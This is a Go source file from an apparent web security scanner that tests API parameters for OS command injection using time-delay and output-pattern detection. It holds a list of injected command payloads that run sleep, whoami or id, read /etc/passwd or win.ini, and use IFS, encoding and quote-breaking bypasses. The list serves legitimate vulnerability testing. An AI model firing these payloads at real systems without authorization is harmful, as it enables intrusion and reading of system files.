package detector

import (
	"encoding/json"
	"fmt"
	"os"
	"strings"
	"time"

	"github.com/GoodNewsRing/GoodNewsRingSecurityTests/pkg/config"
	"github.com/GoodNewsRing/GoodNewsRingSecurityTests/pkg/scanner"
	"github.com/GoodNewsRing/GoodNewsRingSecurityTests/pkg/utils"
)

// CommandInjectionScanner 命令注入扫描器
type CommandInjectionScanner struct {
	client   *utils.HTTPClient
	payloads []CommandPayload
}

// CommandPayload 命令注入测试Payload
type CommandPayload struct {
	Value           string        `json:"value"`
	DetectionType   string        `json:"detection_type"` // time, error, pattern
	ExpectedDelay   time.Duration `json:"expected_delay,omitempty"`
	ExpectedPattern string        `json:"expected_pattern,omitempty"`
	Description     string        `json:"description"`
}

// NewCommandInjectionScanner 创建命令注入扫描器
func NewCommandInjectionScanner() *CommandInjectionScanner {
	return &CommandInjectionScanner{
		payloads: getCommandInjectionDefaultPayloads(),
	}
}

// Name 返回扫描器名称
func (s *CommandInjectionScanner) Name() string {
	return "CommandInjectionScanner"
}

// Description 返回扫描器描述
func (s *CommandInjectionScanner) Description() string {
	return "检测命令注入漏洞"
}

// Scan 执行命令注入扫描
func (s *CommandInjectionScanner) Scan(target string, options *scanner.ScanOptions) ([]scanner.Vulnerability, error) {
	var vulnerabilities []scanner.Vulnerability
	s.client = newConfiguredHTTPClient(target, options)

	// 使用API目录获取端点
	catalog := config.GetDefaultAPICatalog()
	catalog.BaseURL = target

	// 获取可能存在命令注入的端点
	cmdEndpoints := s.getCommandInjectionEndpoints(catalog, options)

	for _, endpoint := range cmdEndpoints {
		// 测试每个参数
		for _, param := range endpoint.Parameters {
			// 跳过 WebSocket 方法
			if endpoint.Method == "WS" {
				continue
			}
			vuln := s.testCommandInjection(endpoint, param)
			if vuln != nil {
				vulnerabilities = append(vulnerabilities, *vuln)
				break // 找到一个漏洞就停止测试该端点
			}
		}
	}

	return vulnerabilities, nil
}

// getCommandInjectionEndpoints 获取可能存在命令注入的端点
func (s *CommandInjectionScanner) getCommandInjectionEndpoints(catalog *config.APICatalog, options *scanner.ScanOptions) []config.Endpoint {
	var endpoints []config.Endpoint

	cmdKeywords := []string{"cmd", "command", "exec", "shell", "ping", "host", "ip", "domain", "lookup", "nslookup", "dig", "traceroute"}

	allEndpoints := applyEndpointSelection(catalog, options)
	for _, endpoint := range allEndpoints {
		// 跳过 WebSocket 端点
		if endpoint.Method == "WS" {
			continue
		}

		// 检查端点路径是否包含命令相关关键词
		pathLower := strings.ToLower(endpoint.Path)
		for _, keyword := range cmdKeywords {
			if strings.Contains(pathLower, keyword) {
				endpoints = append(endpoints, endpoint)
				break
			}
		}

		// 检查参数名是否包含命令相关关键词
		for _, param := range endpoint.Parameters {
			paramLower := strings.ToLower(param.Name)
			for _, keyword := range cmdKeywords {
				if strings.Contains(paramLower, keyword) {
					// 避免重复添加
					alreadyAdded := false
					for _, e := range endpoints {
						if e.Path == endpoint.Path && e.Method == endpoint.Method {
							alreadyAdded = true
							break
						}
					}
					if !alreadyAdded {
						endpoints = append(endpoints, endpoint)
					}
					break
				}
			}
		}
	}

	return endpoints
}

// testCommandInjection 测试命令注入
func (s *CommandInjectionScanner) testCommandInjection(endpoint config.Endpoint, param config.Parameter) *scanner.Vulnerability {
	// 准备测试payloads
	testPayloads := []struct {
		value       string
		detectType  string
		description string
	}{
		// 时间延迟检测
		{"; sleep 3", "time", "分号 + sleep命令"},
		{"| sleep 3", "time", "管道 + sleep命令"},
		{"`sleep 3`", "time", "反引号 + sleep命令"},
		{"$(sleep 3)", "time", "命令替换 + sleep"},
		{"&& sleep 3", "time", "逻辑与 + sleep命令"},
		{"|| sleep 3", "time", "逻辑或 + sleep命令"},
		{"& sleep 3", "time", "后台执行 + sleep命令"},

		// 错误/输出检测
		{"; cat /etc/passwd", "pattern", "读取passwd文件"},
		{"| cat /etc/passwd", "pattern", "管道读取文件"},
		{"`cat /etc/passwd`", "pattern", "反引号读取文件"},
		{"$(cat /etc/passwd)", "pattern", "命令替换读取文件"},
		{"; whoami", "pattern", "执行whoami命令"},
		{"| whoami", "pattern", "管道执行whoami"},
		{"; id", "pattern", "执行id命令"},
		{"| id", "pattern", "管道执行id"},

		// Windows命令
		{"& ping -n 3 127.0.0.1", "time", "Windows ping延迟"},
		{"| ping -n 3 127.0.0.1", "time", "Windows ping延迟"},
		{"; type C:\\Windows\\win.ini", "pattern", "读取Windows系统文件"},
		{"| type C:\\Windows\\win.ini", "pattern", "管道读取Windows文件"},

		// 绕过技巧
		{";${IFS}sleep${IFS}3", "time", "IFS绕过空格"},
		{";sleep$IFS$3", "time", "IFS变量绕过"},
		{"%3Bsleep%203", "time", "URL编码绕过"},
		{";\\sleep\\ 3", "time", "反斜杠绕过"},
		{"';sleep 3;'", "time", "引号包裹"},
		{"\";sleep 3;#", "time", "双引号+注释"},
	}

	// 记录正常请求的基线时间
	baselineTime := s.getBaselineTime(endpoint, param)

	for _, test := range testPayloads {
		vuln := s.testPayload(endpoint, param, test.value, test.detectType, baselineTime)
		if vuln != nil {
			vuln.Description = fmt.Sprintf("在 %s 接口的 %s 参数中发现命令注入漏洞。%s", endpoint.Path, param.Name, test.description)
			return vuln
		}
	}

	return nil
}

// getBaselineTime 获取正常请求基线时间
func (s *CommandInjectionScanner) getBaselineTime(endpoint config.Endpoint, param config.Parameter) time.Duration {
	path := endpoint.Path
	for _, p := range endpoint.Parameters {
		if p.Type == "path" {
			defaultValue := "1"
			if p.DataType == "string" {
				defaultValue = "test"
			}
			path = strings.Replace(path, ":"+p.Name, defaultValue, -1)
		}
	}

	start := time.Now()

	// 发送正常请求
	switch endpoint.Method {
	case "GET":
		params := map[string]string{}
		if param.Type == "query" {
			params[param.Name] = "test"
		}
		s.client.Get(path, params)
	case "POST":
		body := fmt.Sprintf(`{"%s": "test"}`, param.Name)
		s.client.Post(path, []byte(body))
	}

	return time.Since(start)
}

// testPayload 测试单个payload
func (s *CommandInjectionScanner) testPayload(endpoint config.Endpoint, param config.Parameter, payload, detectType string, baselineTime time.Duration) *scanner.Vulnerability {
	path := endpoint.Path

	// 替换路径参数
	for _, p := range endpoint.Parameters {
		if p.Type == "path" {
			defaultValue := "1"
			if p.DataType == "string" {
				defaultValue = "test"
			}
			path = strings.Replace(path, ":"+p.Name, defaultValue, -1)
		}
	}

	start := time.Now()

	var resp *utils.HTTPResponse
	var err error

	switch param.Type {
	case "query":
		params := map[string]string{param.Name: payload}
		resp, err = s.client.Get(path, params)
	case "body":
		body := fmt.Sprintf(`{"%s": "%s"}`, param.Name, payload)
		resp, err = s.client.Post(path, []byte(body))
	case "path":
		testPath := strings.Replace(path, ":"+param.Name, payload, -1)
		resp, err = s.client.Get(testPath, nil)
	default:
		return nil
	}

	elapsed := time.Since(start)

	if err != nil {
		return nil
	}

	body := resp.GetBodyString()

	// 根据检测类型判断漏洞
	switch detectType {
	case "time":
		// 时间延迟检测 - 如果响应时间显著增加，可能存在命令注入
		expectedDelay := 3 * time.Second
		if elapsed > baselineTime+expectedDelay-500*time.Millisecond {
			return s.createVulnerability(endpoint, param, payload, resp.URL, fmt.Sprintf("响应时间异常增加: %v (基线: %v)", elapsed, baselineTime))
		}

	case "pattern":
		// 模式匹配检测
		if s.checkCommandOutput(body) {
			return s.createVulnerability(endpoint, param, payload, resp.URL, "响应中包含命令执行输出特征")
		}
	}

	return nil
}

// checkCommandOutput 检查响应中是否包含命令输出特征
func (s *CommandInjectionScanner) checkCommandOutput(body string) bool {
	// Linux系统特征
	linuxPatterns := []string{
		`root:x:0:0:`,
		`bin:x:1:1:`,
		`/bin/bash`,
		`/bin/sh`,
		`daemon:x:`,
		`uid=0(root)`,
		`gid=0(root)`,
		`groups=`,
	}

	// Windows系统特征
	windowsPatterns := []string{
		`[extensions]`,
		`[Mail]`,
		`[files]`,
		`Windows IP Configuration`,
		`Primary Dns Suffix`,
		`Node Type`,
		`IP Routing Enabled`,
	}

	// 通用特征
	generalPatterns := []string{
		`uid=`,
		`gid=`,
		`groups=`,
	}

	allPatterns := append(linuxPatterns, windowsPatterns...)
	allPatterns = append(allPatterns, generalPatterns...)

	for _, pattern := range allPatterns {
		if strings.Contains(body, pattern) {
			return true
		}
	}

	return false
}

// createVulnerability 创建漏洞对象
func (s *CommandInjectionScanner) createVulnerability(endpoint config.Endpoint, param config.Parameter, payload, url, evidence string) *scanner.Vulnerability {
	vuln := scanner.NewVulnerability(
		scanner.VulnTypeCommand,
		"命令注入漏洞",
		scanner.SeverityCritical,
	)
	vuln.URL = url
	vuln.Method = endpoint.Method
	vuln.Parameter = param.Name
	vuln.Payload = payload
	vuln.Evidence = evidence
	vuln.Description = fmt.Sprintf("在 %s 接口的 %s 参数中发现命令注入漏洞。攻击者可通过此漏洞在服务器上执行任意系统命令。", endpoint.Path, param.Name)
	vuln.Remediation = "实施命令注入防护措施: 1) 永远不要直接将用户输入拼接到系统命令中; 2) 使用参数化API或白名单验证输入; 3) 实施严格的输入验证和过滤; 4) 使用最小权限运行应用; 5) 考虑使用沙箱环境执行命令"
	vuln.CWE = "CWE-78"
	vuln.CVSS = 9.8
	vuln.Scanner = s.Name()
	vuln.AddTag("command-injection")
	vuln.AddTag("rce")
	vuln.AddTag("os-command-injection")
	vuln.AddReference("https://owasp.org/www-community/attacks/Command_Injection")
	vuln.AddReference("https://portswigger.net/web-security/os-command-injection")

	return vuln
}

// LoadPayloadsFromFile 从文件加载命令注入 payloads
func (s *CommandInjectionScanner) LoadPayloadsFromFile(filepath string) error {
	data, err := os.ReadFile(filepath)
	if err != nil {
		return err
	}

	var payloads []CommandPayload
	if err := json.Unmarshal(data, &payloads); err != nil {
		return err
	}

	s.payloads = payloads
	return nil
}

// getCommandInjectionDefaultPayloads 获取默认命令注入 payloads
func getCommandInjectionDefaultPayloads() []CommandPayload {
	return []CommandPayload{
		{Value: "; sleep 5", DetectionType: "time", ExpectedDelay: 5 * time.Second, Description: "分号 + sleep命令"},
		{Value: "| sleep 5", DetectionType: "time", ExpectedDelay: 5 * time.Second, Description: "管道 + sleep命令"},
		{Value: "`sleep 5`", DetectionType: "time", ExpectedDelay: 5 * time.Second, Description: "反引号 + sleep命令"},
		{Value: "$(sleep 5)", DetectionType: "time", ExpectedDelay: 5 * time.Second, Description: "命令替换 + sleep"},
		{Value: "; cat /etc/passwd", DetectionType: "pattern", ExpectedPattern: "root:x:0:0:", Description: "读取passwd文件"},
		{Value: "| whoami", DetectionType: "pattern", ExpectedPattern: "root", Description: "执行whoami命令"},
	}
}
